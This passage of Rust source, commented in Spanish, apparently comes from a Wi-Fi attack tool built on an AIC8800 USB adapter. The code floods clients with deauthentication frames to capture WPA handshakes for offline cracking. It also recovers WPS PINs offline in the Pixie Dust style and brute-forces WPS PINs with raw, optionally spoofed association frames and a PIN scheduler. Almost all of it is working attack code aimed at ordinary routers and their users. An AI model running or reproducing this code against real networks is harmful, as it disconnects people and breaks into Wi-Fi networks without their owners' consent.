                        println!("[{i}] deauth -> {} enviado fixed-rate (sin ACK) ({}B)", mac_str(&client), pkt.len());
                    }
                    Err(e) => { println!("[{i}] AIC TX ERR {e}"); break; }
                }
                std::thread::sleep(Duration::from_millis(80));
            }
        };

        let mut rxst = RxStats::default();
        let mut flood_sent = 0u32; // 1.0.108: acumulado por cliente (flood temprano)
        let (mut txdone, mut sent) = (0u32, 0u32);
        let max_cycles: u32 = 3;
        let mut cycles = 0u32;
        loop {
            cycles += 1;
            // Primer ciclo: rafaga completa; siguientes: la mitad (basta para
            // re-disparar sin machacar un 4-way que ya esta en curso).
            let burst = if cycles == 1 { count } else { (count / 2).max(2) };
            send_deauth(&h, burst, &mut txdone, &mut sent);
            let deadline = Instant::now() + Duration::from_secs(observe_secs);
            while Instant::now() < deadline {
                drain_rx(&h, &mut db, &mut pcap, &mut rxst, 1000);
                if target_m1_m2_observed(rxst.m1_client, rxst.m2_client) { break; }
            }
            println!("AIC_DEAUTH_CLIENT ciclo {cycles}/{max_cycles}: assoc={} data={} eapol={} m1={} m2={} m1_client={} m2_client={}",
                rxst.assoc_req, rxst.data_after, rxst.eapol, rxst.m1, rxst.m2, rxst.m1_client, rxst.m2_client);
            // 1.0.108 flood TEMPRANO tras el ciclo 1 (antes solo al final,
            // tras 3 ciclos: con móviles que ignoran el deauth puntual se
            // quemaba toda la ventana). Mismo flood bidireccional medido;
            // con MFPR=1 el deauth sin protección se ignora y se dice claro.
            if cycles == 1 && !target_m1_m2_observed(rxst.m1_client, rxst.m2_client) {
                if mfpr {
                    println!("  PMF obligatorio (MFPR=1): el deauth sin proteccion se ignora; el 4-way no se puede forzar por deauth.");
                } else if rxst.data_after > 0 {
                    println!("AIC_DEAUTH_CLIENT sin M2 del cliente tras ciclo 1: flood bidireccional temprano (AP->STA, STA->AP, broadcast)");
                    let f_ap2cli = build_aic_mgmt_frame(0x00C0, client, bssid, bssid, &reason.to_le_bytes());
                    let f_cli2ap = build_aic_mgmt_frame(0x00C0, bssid, client, bssid, &reason.to_le_bytes());
                    let f_bcast  = build_aic_mgmt_frame(0x00C0, [0xff; 6], bssid, bssid, &reason.to_le_bytes());
                    let bstatus = AIC_TXSTATUS_FIXED_RATE | AIC_RATE_6M_20MHZ;
                    let flood_end = Instant::now() + Duration::from_secs(6);
                    while Instant::now() < flood_end {
                        for fr in [&f_ap2cli, &f_cli2ap, &f_bcast] {
                            let pkt = build_aic_data_packet(fr, vif, 0xFF, bstatus, TXU_CNTRL_MGMT);
                            if send_aic_data(&h, &pkt, false).is_ok() { flood_sent += 1; }
                        }
                        drain_rx(&h, &mut db, &mut pcap, &mut rxst, 120);
                    }
                    println!("AIC_DEAUTH_CLIENT flood sent={flood_sent} assoc={} eapol={} m1={} m2={} m2_cliente={} m3={}",
                        rxst.assoc_req, rxst.eapol, rxst.m1, rxst.m2, rxst.m2_client, rxst.m3);
                    if !target_m1_m2_observed(rxst.m1_client, rxst.m2_client) {
                        drain_rx(&h, &mut db, &mut pcap, &mut rxst, 8_000);
                    }
                }
            }
            if target_m1_m2_observed(rxst.m1_client, rxst.m2_client) || cycles >= max_cycles { break; }
            // Sin evidencia de que el cliente siga por aqui, no insistir.
            if rxst.m1 == 0 && rxst.assoc_req == 0 && rxst.data_after == 0 {
                println!("  sin M1/assoc/datos del objetivo: no se insiste con mas deauth");
                break;
            }
        }

        // 3b) El flood bidireccional va ahora TEMPRANO, tras el ciclo 1
        // (1.0.108): en el caso medido (móviles 5 GHz) el deauth puntual
        // no basta y esperar a 3 ciclos quemaba la ventana sin M2.
        // 3c) cola extra SIN flood: si hubo M1 pero no el M2 del cliente
        //     (4-way incompleto), dar una ventana corta por si el M2 llega o se
        //     retransmite unos segundos despues. No se repite si el flood ya
        //     hizo su cola (flood_sent>0).
        if !target_m1_m2_observed(rxst.m1_client, rxst.m2_client) && rxst.m1_client > 0 && flood_sent == 0 {
            println!("AIC_DEAUTH_CLIENT M1 sin M2 del cliente: cola extra 8s para cazar el M2 tardio");
            drain_rx(&h, &mut db, &mut pcap, &mut rxst, 8_000);
        }
        let pair_client = target_m1_m2_observed(rxst.m1_client, rxst.m2_client);
        println!("AIC_DEAUTH_CLIENT_RESULT client={} mode={rate_mode} tx={txdone} sent={sent} cycles={cycles} frames_after={} data_after={} reassoc={} probes={} eapol={} m1={} m2={} m3={} m1_client={} m2_client={} pair_client={} flood={flood_sent}",
            mac_str(&client), rxst.client_frames, rxst.data_after, rxst.assoc_req, rxst.probes,
            rxst.eapol, rxst.m1, rxst.m2, rxst.m3, rxst.m1_client, rxst.m2_client, pair_client as u8);
        if pair_client {
            println!("M1 y M2 observados del cliente {}: el conversor .22000 verificara si forman un hash utilizable.", mac_str(&client));
        } else if rxst.m1_client > 0 {
            println!("M1 SIN M2: el AP reintenta el 4-way y el cliente no contesta (desconectado o en otra banda).");
        } else if rxst.assoc_req > 0 {
            println!("Reasociacion observada sin M1+M2 del cliente en la ventana de captura.");
        } else if rxst.eapol > 0 {
            println!("EAPOL CAPTURADO sin pareja M1+M2: m1={} m2={} m3={} en {freq} MHz", rxst.m1, rxst.m2, rxst.m3);
        } else if rxst.client_frames <= 5 && rxst.data_after == 0 {
            println!("DEAUTH PROBABLE: {} dejo de enviar datos tras el deauth (sin re-asoc en {}s; puede haber cambiado de banda)", mac_str(&client), observe_secs);
        } else if sent > 0 {
            println!("deauth enviado ({sent}, txdone={txdone}) pero el cliente sigue con datos en {}s (posible PMF o rate)", observe_secs);
        }
        if pair_client { break; }
        } // 1.0.108: fin del bucle de candidatos (hasta 3; para al lograr M1+M2)
    }
    // E0-46 F5: Pixie offline (M1/M2/M3/M5/M7 + AuthKey/E-S1/E-S2). No usa el
    // AIC ni transmite: deriva el PIN de una captura con pixiewps-equivalent.
    // args: aic_fw.exe pixie <pke> <pkr> <ehash1> <ehash2> <authkey> <es1> <es2>
    //       (hex, con :/-/espacios permitidos). Salida PIXIE_PIN=<8 dígitos>
    //       o PIXIE_NONE=no_match.
    if md == "pixie" {
        let a: Vec<String> = std::env::args().skip(2).collect();
        let get = |i: usize, n: usize| -> Option<Vec<u8>> {
            a.get(i).and_then(|s| hex_exact(s, n))
        };
        let (Some(pke), Some(pkr), Some(h1), Some(h2), Some(auth), Some(es1), Some(es2)) = (
            get(0, 192),
            get(1, 192),
            get(2, 32),
            get(3, 32),
            get(4, 32),
            get(5, 16),
            get(6, 16),
        ) else {
            println!("PIXIE_NONE=usage pixie <pke> <pkr> <ehash1> <ehash2> <authkey> <es1> <es2>");
            return;
        };
        let pke: [u8; 192] = pke.try_into().unwrap();
        let pkr: [u8; 192] = pkr.try_into().unwrap();
        let h1: [u8; 32] = h1.try_into().unwrap();
        let h2: [u8; 32] = h2.try_into().unwrap();
        let auth: [u8; 32] = auth.try_into().unwrap();
        let es1: [u8; 16] = es1.try_into().unwrap();
        let es2: [u8; 16] = es2.try_into().unwrap();
        match wps_proto::pixie_recover_pin(&auth, &pke, &pkr, &h1, &h2, &es1, &es2) {
            Some(pin) => println!("PIXIE_PIN={}", String::from_utf8_lossy(&pin)),
            None => println!("PIXIE_NONE=no_match"),
        }
        return;
    }
    // E0-46 F3/F4: WPS enrollee PIN nativo (AIC8800D80, sin Npcap).
    // args: aic_wps_probe <BSSID> <freq> <ssid_hex> <pin8|auto|auto:P1:P2>
    //       [max_attempts] [delay_ms] [step_timeout_ms]
    if md == "aic_wps_probe" {
        let bssid = std::env::args().nth(2).and_then(|s| parse_mac(&s));
        let Some(bssid) = bssid else {
            println!("usage: aic_fw.exe aic_wps_probe <BSSID> <freq> <ssid_hex> <pin8|auto[:P1:P2]> [max_attempts] [delay_ms] [step_timeout_ms]");
            return;
        };
        let freq: u16 = std::env::args().nth(3).and_then(|s| s.parse().ok()).unwrap_or(2412);
        let ssid_hex = std::env::args().nth(4).unwrap_or_default();
        let ssid_bytes: Vec<u8> = (0..ssid_hex.len() / 2)
            .filter_map(|i| u8::from_str_radix(ssid_hex.get(i * 2..i * 2 + 2)?, 16).ok())
            .collect();
        let pin_raw = std::env::args().nth(5).unwrap_or_else(|| "12345670".to_string());
        let max_attempts: u64 = std::env::args().nth(6).and_then(|s| s.parse().ok()).unwrap_or(1);
        let delay_ms: u64 = std::env::args().nth(7).and_then(|s| s.parse().ok()).unwrap_or(200);
        let step_timeout_ms: u64 = std::env::args().nth(8).and_then(|s| s.parse().ok()).unwrap_or(15000);
        let mut single_pin: Option<[u8; 8]> = None;
        let mut loop_start: Option<(u16, u16)> = None;
        let mut pbc_mode = false;
        if pin_raw.eq_ignore_ascii_case("pbc") {
            // PBC (Push Button): el registrador debe estar en ventana PBC.
            // Se usa el device password PBC "00000000" y DevPasswordID=0x0004.
            single_pin = Some(*b"00000000");
            pbc_mode = true;
            println!("AIC_WPS_PROBE pbc_mode=true (DevPasswordID=PBC, pin=00000000)");
        } else if pin_raw == "auto" || pin_raw.starts_with("auto:") {
            if let Some(rest) = pin_raw.strip_prefix("auto:") {
                let mut parts = rest.split(':');
                let p1 = parts.next().and_then(|s| s.parse::<u16>().ok());
                let p2 = parts.next().and_then(|s| s.parse::<u16>().ok());
                match (p1, p2, parts.next()) {
                    (Some(p1), Some(p2), None) if p1 <= 9999 && p2 <= 999 => {
                        loop_start = Some((p1, p2));
                    }
                    _ => {
                        println!("AIC_WPS_PROBE_RESULT error=arg_inv pin=auto ssid_len={}", ssid_bytes.len());
                        return;
                    }
                }
            } else {
                loop_start = Some((0, 0));
            }
        } else {
            let mut pin_digits: Vec<u32> = pin_raw.chars().filter_map(|c| c.to_digit(10)).collect();
            if pin_digits.len() == 7 {
                let v7: u32 = pin_digits.iter().fold(0, |a, d| a * 10 + d);
                pin_digits.push(wps_pin_checksum(v7));
            }
            if pin_digits.len() == 8 {
                let mut p = [0u8; 8];
                for (i, d) in pin_digits.iter().enumerate() {
                    p[i] = b'0' + *d as u8;
                }
                single_pin = Some(p);
            }
        }
        if (single_pin.is_none() && loop_start.is_none())
            || ssid_bytes.is_empty()
            || step_timeout_ms < 1000
        {
            println!(
                "AIC_WPS_PROBE_RESULT error=arg_inv pin={} ssid_len={}",
                pin_raw,
                ssid_bytes.len()
            );
            return;
        }
        use rand::RngCore;
        let mut rng = rand::thread_rng();
        // Modo stale (cont.125): STA ya asociada por el vendor (MAC del
        // dispositivo); se saltan auth/assoc y se va directo a EAPOL.
        let stale = std::env::var("AIC_WPS_STALE").map(|v| v != "0").unwrap_or(false);
        let assocspoof = std::env::var("AIC_WPS_ASSOCSPOOF").map(|v| v != "0").unwrap_or(false);
        let flood_ap = std::env::var("AIC_WPS_FLOOD").map(|v| v != "0").unwrap_or(false);
        let dual = std::env::var("AIC_WPS_DUAL").map(|v| v != "0").unwrap_or(false); // cont.125: dual rompe RX monitor; solo experimental
        // WPS probe: sesión STA única con MAC real del chip vía MM_GET_MAC_ADDR
        // (init_mlme_k → bring_up_mac), sin vif monitor + reset previo.
        // Si AIC_WPS_STA_MAC está fijado, se respeta (spoof); si no, la MAC efuse.
        let mut sta = STA_M;
        if let Some(m) = std::env::var("AIC_WPS_STA_MAC").ok().and_then(|s| parse_mac(&s)) {
            sta = m;
        }
        // Monitor-only vif (probado cont.176/187): TXU_CNTRL_MGMT en monitor irradia auth/assoc.
        let Some((mon_vif, chip_mac)) = bring_up_mac(&h, &mut buf, VIF_MON, None, "MM_ADD_IF(mon_wps)") else {
            println!("ERROR: no se pudo crear la vif monitor (WinUSB/driver)");
            std::process::exit(3);
        };
        // STA vif extra para SM_CONNECT (estado firmware/staid para TX data EAPOL).
        let sta_fw_vif = add_if_k(&h, &mut buf, VIF_STA, chip_mac, "MM_ADD_IF(sta_fw)").unwrap_or(mon_vif);
        let sta_vif = mon_vif; // alias compat: TX mgmt OTA usa monitor
        // La identidad STA real para SM_CONNECT es la MAC del chip (salvo override).
        if std::env::var("AIC_WPS_STA_MAC").ok().is_none() {
            sta = chip_mac;
        }
        let mode_label = if loop_start.is_some() { "loop" } else { "single" };
        let pin_label = if let Some(p) = &single_pin { wps_mask(p) } else { "auto".to_string() };
        println!(
            "AIC_WPS_PROBE start bssid={} freq={freq} sta={} pin={} mode={mode_label}",
            mac_str(&bssid),
            mac_str(&sta),
            pin_label,
            mode_label = mode_label,
        );
        println!("AIC_WPS_PROBE vif={sta_vif} sta={} bssid={} freq={freq}",
            mac_str(&sta), mac_str(&bssid));
        let mut db = vec![0u8; RX_URB_BUF];
        // 0) RSN IE del AP (beacon/probe, 2 s) para el Assoc.
        let mut rsn_ie: Option<Vec<u8>> = None;
        if !stale || assocspoof {
            let dl = Instant::now() + Duration::from_secs(6);
            while Instant::now() < dl {
                let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(300)) {
                    Ok(n) => n,
                    Err(_) => continue,
                };
                for (rf, f) in rx_frames(&db, n) {
                    let ft = (rf.fc >> 2) & 3;
                    let st = (rf.fc >> 4) & 0xf;
                    if ft == 0 && (st == 8 || st == 5) && rf.a3 == bssid && rsn_ie.is_none() {
                        if let Some(ie) = parse_rsn_ie(f) {
                            rsn_ie = Some(ie);
                        }
                    }
                }
                if rsn_ie.is_some() {
                    break;
                }
            }
        }
        println!("AIC_WPS_PROBE rsn={}", if rsn_ie.is_some() { "del AP" } else { "generica" });
        // DH propio (1536, g=2) + nonce enrollee + UUID-E.
        let prime = dh_prime();
        let privk = loop {
            let mut rb = [0u8; 192];
            rng.fill_bytes(&mut rb);
            let v = num_bigint::BigUint::from_bytes_be(&rb);
            if v >= num_bigint::BigUint::from(2u32) && v < prime {
                break v;
            }
        };
        // 1) Asociación vía SM_CONNECT (firmware MLME, TASK_SM) en vif STA.
        //    El vif monitor no ACKea y el AP descarta AssocReq en silencio.
        //    SM_CONNECT usa ACKs de hardware y control-port host para EAPOL.
        let mut assoc_status: Option<u16>;
        let mut assoc_ie_link: Vec<u8> = Vec::new();
        let sta_vif = if stale && !assocspoof {
            println!("AIC_WPS_PROBE modo stale: salta SM_CONNECT (STA ya asociada por vendor)");
            assoc_status = Some(0);
            sta_vif
        } else {
            // La vif STA ya existe (creada por bring_up_mac con MAC real);
            // solo fijar canal en vif STA.

            // Canal (monitor)
            let band: u8 = if freq > 3000 { 1 } else { 0 };
            {
                let mut chp: Vec<u8> = vec![band, 0];
                chp.extend_from_slice(&freq.to_le_bytes());
                chp.extend_from_slice(&freq.to_le_bytes());
                chp.extend_from_slice(&0u16.to_le_bytes());
                chp.push(20); chp.push(0); chp.push(0);
                match send_c(&h, &mut buf, "MM_SET_CHANNEL", MM_SET_CHANNEL_REQ, TASK_MM, &chp, MM_SET_CHANNEL_REQ + 1, 2000) {
                    Some(p) => println!("AIC_WPS_PROBE set_channel CFM status={} power={}",
                        p.first().copied().unwrap_or(255), p.get(1).copied().unwrap_or(255)),
                    None => println!("AIC_WPS_PROBE STA set_channel SIN CFM"),
                }
            }

            // SCANU_START fiel al vendor: 39 canales wildcard, ssid[0].len=0 @252,
            // bssid wildcard @352, vif @366, chan_cnt @367, ssid_cnt @368, no_cck @369,
            // duration @372=0. Una pasada (sin tormenta); se rompe al ver el objetivo.
            let mut wps_ie_cap: Option<Vec<u8>> = None;
            // cont.208-210: el scan deja el estado/vif en una condición donde el raw
            // auth/assoc no responde (status None); NO_SCAN es el path que asocia.
            // El scan queda opt-in (AIC_WPS_SCAN/flag) para capturar el IE real
            // del AP o el RSN; el assoc usa RSN genérico + IE WPS construido.
            let do_scan = std::env::var("AIC_WPS_SCAN").ok().as_deref() == Some("1")
                || std::path::Path::new(r"C:\Users\Public\aic_wps_scan.flag").exists();
            if !do_scan { println!("AIC_WPS_PROBE scan omitido (NO_SCAN por defecto; AIC_WPS_SCAN/flag para escanear)"); }
            if do_scan {
                let mut sp = build_scanu_39ch_params(sta_vif);
                // Sobreescribir ssid[0] con el SSID objetivo (mejor poblar caché).
                let lssid = ssid_bytes.len().min(32);
                sp[252] = lssid as u8;
                sp[253..253 + lssid].copy_from_slice(&ssid_bytes[..lssid]);
                match send_c(&h, &mut buf, "SCANU_START", SCANU_START_REQ, TASK_SCANU, &sp, SCANU_START_CFM_ADDTIONAL, 4000) {
                    Some(p) => println!("AIC_WPS_PROBE scan CFM_ADD vif={} status={} result_cnt={}",
                        p.first().copied().unwrap_or(255), p.get(1).copied().unwrap_or(255), p.get(2).copied().unwrap_or(255)),
                    None => println!("AIC_WPS_PROBE scan SIN CFM_ADD"),
                }
                let mut scan_results = 0u32;
                let mut scan_done = false;
                let mut target_seen = false;
                let sdl = Instant::now() + Duration::from_secs(12);
                while Instant::now() < sdl {
                    let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(300)) {
                        Ok(n) => n, Err(_) => continue,
                    };
                    let mut off = 0usize;
                    while let Some((pkt, adv)) = urb_packet_at(&db[..n], off) {
                        if pkt.len() >= 16 {
                            let id = u16::from_le_bytes([pkt[4], pkt[5]]);
                            let plen = u16::from_le_bytes([pkt[10], pkt[11]]) as usize;
                            if id == first_msg(TASK_SCANU) + 1 { scan_done = true; }
                            if id == first_msg(TASK_SCANU) + 4 && pkt.len() >= 16 + plen && plen >= 48 {
                                scan_results += 1;
                                let prm = &pkt[16..16 + plen];
                                let mut b = [0u8; 6]; b.copy_from_slice(&prm[22..28]);
                                if b == bssid {
                                    target_seen = true;
                                    if rsn_ie.is_none() && prm.len() > 48 {
                                        let ies = &prm[48..];
                                        let mut j = 0usize;
                                        while j + 2 <= ies.len() {
                                            let eid = ies[j]; let el = ies[j + 1] as usize;
                                            let end = (j + 2 + el).min(ies.len());
                                            if eid == 48 && rsn_ie.is_none() {
                                                rsn_ie = Some(ies[j + 2..end].to_vec());
                                            }
                                            if eid == 221 && end >= j + 6
                                                && &ies[j + 2..j + 5] == &[0x00, 0x50, 0xF2]
                                                && ies[j + 5] == 0x04 {
                                                wps_ie_cap = Some(ies[j..end].to_vec());
                                            }
                                            j = end;
                                        }
                                    }
                                }
                            }
                            off += adv;
                        }
                        if target_seen || scan_done { break; }
                    }
                    if target_seen || scan_done { break; }
                }
                println!("AIC_WPS_PROBE scan results={} target_seen={} done={}", scan_results, target_seen, scan_done);
                if std::env::var("AIC_WPS_DUMP_WPS").ok().as_deref() == Some("1")
                    || std::path::Path::new(r"C:\Users\Public\aic_wps_dump_wps.flag").exists()
                    {
                    if let Some(ref v) = wps_ie_cap {
                        let _ = std::fs::write(r"C:\Users\Public\aic_wps_ie.bin", v);
                        println!("AIC_WPS_PROBE wps_ie_dump={}B hex={}", v.len(),
                            v.iter().map(|b| format!("{b:02x}")).collect::<String>());
                    } else {
                        println!("AIC_WPS_PROBE wps_ie_cap NO ENCONTRADA");
                    }
                }
            }

            // ie_buf: RSN (real del beacon si existe; si no genérico vendor-like)
            // + WPS IE. Flags WPA_WPA2_IN_USE(8) como vendor. (sm7-9: variar RSN/flags
            // no cambió status=1, pero se mantiene alineación fiel al vendor.)
            let generic_rsn: [u8; 20] = [0x01,0x00, 0x00,0x0f,0xac,0x04, 0x01,0x00, 0x00,0x0f,0xac,0x04,
                                         0x01,0x00, 0x00,0x0f,0xac,0x02, 0x00,0x00];
            let rsn = rsn_ie.as_deref().unwrap_or(&generic_rsn);
            let mut ie_buf: Vec<u8> = Vec::new();
            ie_buf.push(48u8);
            ie_buf.push(rsn.len().min(255) as u8);
            ie_buf.extend_from_slice(&rsn[..rsn.len().min(255)]);
            // WPS IE de (Re)Association Request: por defecto el IE completo que
            // asocia OTA en los APs medidos; `AIC_WPS_IE_STD=1` usa el minimo
            // estandar de hostap (Version 0x104A + RequestType 0x103A, opt-in).
            let wps_ie = select_wps_assoc_ie(wps_assoc_ie_std_requested(), sta);
            ie_buf.extend_from_slice(&wps_ie);
            let ie_len = ie_buf.len().min(256) as u16;
            ie_buf.truncate(256);
            ie_buf.resize(256, 0);
            // Override solo explicito para diagnostico (nunca el IE del beacon:
            // ese es el del registrador y no el de un AssocReq de enrollee).
            let wps_ie_use: Vec<u8> = match std::env::var("AIC_WPS_IE_FILE").ok() {
                Some(p) if !p.is_empty() => std::fs::read(&p).unwrap_or_else(|_| wps_ie.clone()),
                _ => wps_ie.clone(),
            };
            println!("AIC_WPS_PROBE wps_ie_use={}B hex={}", wps_ie_use.len(),
                wps_ie_use.iter().map(|b| format!("{b:02x}")).collect::<String>());
            assoc_ie_link = wps_ie_use.clone();

            // D-04 cont.176-179: SM_CONNECT devuelve IND status=1 y no emite Auth en aire.
            // Camino probado (cont.176): vif monitor + TXU_CNTRL_MGMT + auth/assoc raw.
            let _ = set_monitor_channel(&h, &mut buf, freq);
            println!("AIC_WPS_PROBE raw_assoc tx_vif={} sta={} bssid={}", sta_vif, mac_str(&sta), mac_str(&bssid));

            // Auth (Open System) + AssocReq raw, hasta 3 intentos si no asocia:
            // la vif monitor no ACKea Auth/AssocResp y el AP puede no completar
            // el estado al primer intercambio.
            let mgmt_status = wps_tx_status(freq, false, true);
            let mut assoc_ok = false;
            for assoc_try in 1..=3u8 {
                let auth = build_aic_mgmt_frame(0x00B0, bssid, sta, bssid, &[0, 0, 1, 0, 0, 0]);
                let auth_pkt = build_aic_data_packet(&auth, sta_vif, 0xFF, mgmt_status, TXU_CNTRL_MGMT);
                let _ = send_aic_data(&h, &auth_pkt, false);
                let mut auth_resp_n: u32 = 0;
                let mut mgmt_to_us: u32 = 0;
                let dl_auth = Instant::now() + Duration::from_secs(2);
                while Instant::now() < dl_auth {
                    let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(200)) { Ok(n) => n, Err(_) => continue };
                    for (rf, _) in rx_frames(&db, n) {
                        let ft = (rf.fc >> 2) & 3; let st = (rf.fc >> 4) & 0xf;
                        if ft == 0 && rf.a1 == sta { mgmt_to_us += 1; if st == 11 { auth_resp_n += 1; } }
                    }
                }
                println!("AIC_WPS_PROBE raw_auth try={} auth_resp={} mgmt_to_us={}", assoc_try, auth_resp_n, mgmt_to_us);

                // AssocReq plain+RSN+WPS (cont.194: el AP responde EAP-WSC solo si la
                // Assoc lleva el IE WPS junto al RSN; cont.182 sin RSN rechazaba 12).
                let assoc_req = build_aic_assoc_req_wps_ie(bssid, sta, &ssid_bytes, rsn_ie.as_deref(), &wps_ie_use);
                let assoc_pkt = build_aic_data_packet(&assoc_req, sta_vif, 0xFF, mgmt_status, TXU_CNTRL_MGMT);
                let _ = send_aic_data(&h, &assoc_pkt, false);
                assoc_ok = false;
                let mut assoc_status_code: Option<u16> = None;
                let mut assoc_resp_n: u32 = 0;
                let dl_assoc = Instant::now() + Duration::from_secs(5);
                while Instant::now() < dl_assoc {
                    let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(200)) { Ok(n) => n, Err(_) => continue };
                    for (rf, f) in rx_frames(&db, n) {
                        let ft = (rf.fc >> 2) & 3; let st = (rf.fc >> 4) & 0xf;
                        if ft == 0 && rf.a1 == sta && st == 1 {
                            assoc_resp_n += 1;
                            let fixed = 24usize;
                            if f.len() >= fixed + 6 {
                                assoc_status_code = Some(u16::from_le_bytes([f[fixed+2], f[fixed+3]]));
                                if assoc_status_code == Some(0) { assoc_ok = true; }
                            } else { assoc_ok = true; }
                        }
                    }
                }
                println!("AIC_WPS_PROBE raw_assoc try={} assoc_ok={} status_code={:?} assoc_resp={}", assoc_try, assoc_ok, assoc_status_code, assoc_resp_n);
                if assoc_ok { break; }
                if assoc_try < 3 {
                    std::thread::sleep(Duration::from_millis(300));
                }
            }
            // SM_CONNECT en vif STA para crear estado firmware (staid) para TX data.
            // El MLME puede fallar en aire (IND status=1) pero CFM=0 crea estado interno.
            {
                let mut psm: Vec<u8> = Vec::with_capacity(320);
                psm.push(ssid_bytes.len().min(32) as u8);
                let mut ssid_arr = vec![0u8; 32];
                ssid_arr[..ssid_bytes.len().min(32)].copy_from_slice(&ssid_bytes[..ssid_bytes.len().min(32)]);
                psm.extend_from_slice(&ssid_arr);
                psm.push(0);
                psm.extend_from_slice(&bssid);
                psm.extend_from_slice(&freq.to_le_bytes());
                psm.push(band); psm.push(0); psm.push(0);
                psm.extend_from_slice(&[0u8; 3]);
                psm.extend_from_slice(&0x0000_0008u32.to_le_bytes());
                psm.extend_from_slice(&[0x88u8, 0x8E]);
                psm.extend_from_slice(&ie_len.to_le_bytes());
                psm.extend_from_slice(&3u16.to_le_bytes());
                psm.push(0); psm.push(0); psm.push(0);
                psm.push(sta_fw_vif);
                psm.extend_from_slice(&[0u8; 2]);
                psm.extend_from_slice(&ie_buf[..ie_len as usize]);
                match send_c(&h, &mut buf, "SM_CONNECT_FW", SM_CONNECT_REQ, TASK_SM, &psm, SM_CONNECT_CFM, 3000) {
                    Some(c) => println!("AIC_WPS_PROBE SM_CONNECT_FW cfm_status={}", c.first().copied().unwrap_or(255)),
                    None => println!("AIC_WPS_PROBE SM_CONNECT_FW SIN CFM"),
                }
                let dl = Instant::now() + Duration::from_secs(3);
                while Instant::now() < dl {
                    let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(200)) { Ok(n) => n, Err(_) => continue };
                    let mut off = 0usize;
                    while let Some((pkt, adv)) = urb_packet_at(&db[..n], off) {
                        if pkt.len() >= 16 && (pkt[2] & 0x7f) == 0x11 {
                            let id = u16::from_le_bytes([pkt[4], pkt[5]]);
                            let plen = u16::from_le_bytes([pkt[10], pkt[11]]) as usize;
                            if id == SM_CONNECT_IND && pkt.len() >= 16 + plen && plen >= 11 {
                                let prm = &pkt[16..16 + plen];
                                println!("AIC_WPS_PROBE SM_CONNECT_FW IND status={} ap_idx={}", u16::from_le_bytes([prm[0], prm[1]]), prm[10]);
                            }
                        }
                        off += adv;
                    }
                }
            }
            assoc_status = if assoc_ok { Some(0) } else { Some(1) };
            println!("AIC_WPS_PROBE asociacion via raw_assoc assoc_status={:?}", assoc_status);
            sta_vif
        };

        // EAPOL/data por vif STA (estado firmware) o monitor (AIC_WPS_DATA_MON=1,
        // cont.194: la vif monitor sí OTA para mgmt; se prueba data con MGMT).
        // cont.213: la vif monitor + TXU_CNTRL_MGMT + staid=0xFF sí transmite
            // data/EAPOL (estart cfm/txdone=true). Es el path por defecto;
            // AIC_WPS_DATA_PLAIN/STA permiten volver a las variantes diagnósticas.
            let data_sta = std::env::var("AIC_WPS_DATA_STA").ok().as_deref() == Some("1")
                || std::path::Path::new(r"C:\Users\Public\aic_wps_data_sta.flag").exists();
            let data_vif = if data_sta { sta_fw_vif } else { mon_vif };
        let send11 = |f: &[u8]| -> String { wps_send_data(&h, data_vif, f, false, freq) };
        let send11w = |f: &[u8]| -> String { wps_send_data(&h, data_vif, f, true, freq) };

        // WpsLink (asociado por raw auth/assoc)
        let link = WpsLink {
            vif: data_vif,
            bssid,
            sta,
            ssid: ssid_bytes.clone(),
            rsn_ie: rsn_ie.clone(),
            freq,
            stale,
            assocspoof,
            flood_ap,
            pbc: pbc_mode,
            assoc_ie: assoc_ie_link.clone(),
            privk,
        };

        let timeout = Duration::from_millis(step_timeout_ms);
        let mut final_rep: Option<WpsAttemptReport> = None;
        let mut single_rep: Option<WpsAttemptReport> = None;
        let mut loop_stop: Option<PinLoopStop>;
        if let Some((p1, p2)) = loop_start {
            if wps_cancel_requested() {
                loop_stop = Some(PinLoopStop::Cancelled { attempts: 0 });
            } else if assoc_status != Some(0) {
                loop_stop = Some(PinLoopStop::Aborted {
                    attempts: 0,
                    reason: "asociacion_no_completada".into(),
                });
            } else {
                let mut sched = PinScheduler::starting_at(p1, p2);
                let mut attempted = 0u64;
                let progress_path = std::env::var("AIC_WPS_PROGRESS_FILE")
                    .ok()
                    .filter(|s| !s.is_empty());
                let inconclusive_retries: u32 = std::env::var("AIC_WPS_INCONCLUSIVE_RETRIES")
                    .ok()
                    .and_then(|v| v.parse().ok())
                    .unwrap_or(3)
                    .clamp(0, 20);
                let stop = PinScheduler::run_pin_loop(&mut sched, max_attempts, |pin| {
                    let first_pin = attempted == 0;
                    attempted += 1;
                    // No reintentar cuando el AP no inicio EAP (sin Identity/M1/M2D/EAP-fail):
                    // los resends internos ya cubrieron la ventana; repetir quema timeout por PIN.
                    let r = retry_inconclusive(&mut |retry| {
                        if (!first_pin || retry > 0) && delay_ms > 0 {
                            std::thread::sleep(Duration::from_millis(delay_ms));
                        }
                        let rep = wps_pin_attempt(&h, &link, pin, timeout);
                        keep_assoc_status(&mut assoc_status, rep.assoc_status);
                        let outcome = rep.outcome();
                        let label = match &outcome {
                            PinAttemptOutcome::FirstHalfRejected(_) => "primera_mitad_rechazada",
                            PinAttemptOutcome::SecondHalfRejected(_) => "segunda_mitad_rechazada",
                            PinAttemptOutcome::Credential(_) => "credencial",
                            PinAttemptOutcome::PinConfirmed(_) => "pin_confirmed",
                            PinAttemptOutcome::Locked(_) => "bloqueado",
                            PinAttemptOutcome::Cancelled => "cancelado",
                            PinAttemptOutcome::Inconclusive(_) => "inconcluso",
                        };
                        if retry == 0 {
                            println!(
                                "AIC_WPS_LOOP intento={} pin={} m4={} m6={} resultado={}",
                                attempted,
                                wps_mask(pin),
                                rep.m4,
                                rep.m6,
                                label
                            );
                        } else {
                            println!(
                                "AIC_WPS_INCONCLUSIVE_RETRY intento={} reintento={} pin={} m4={} m6={} resultado={}",
                                attempted,
                                retry,
                                wps_mask(pin),
                                rep.m4,
                                rep.m6,
                                label
                            );
                        }
                        if let Some(path) = &progress_path {
                            use std::io::Write;
                            let line = if retry == 0 {
                                format!(
                                    "attempt={} max={} pin={} outcome={} m4={} m6={}\n",
                                    attempted,
                                    max_attempts,
                                    wps_mask(pin),
                                    label,
                                    rep.m4,
                                    rep.m6
                                )
                            } else {
                                format!(
                                    "attempt={} max={} pin={} outcome={} m4={} m6={} retry={}\n",
                                    attempted,
                                    max_attempts,
                                    wps_mask(pin),
                                    label,
                                    rep.m4,
                                    rep.m6,
                                    retry
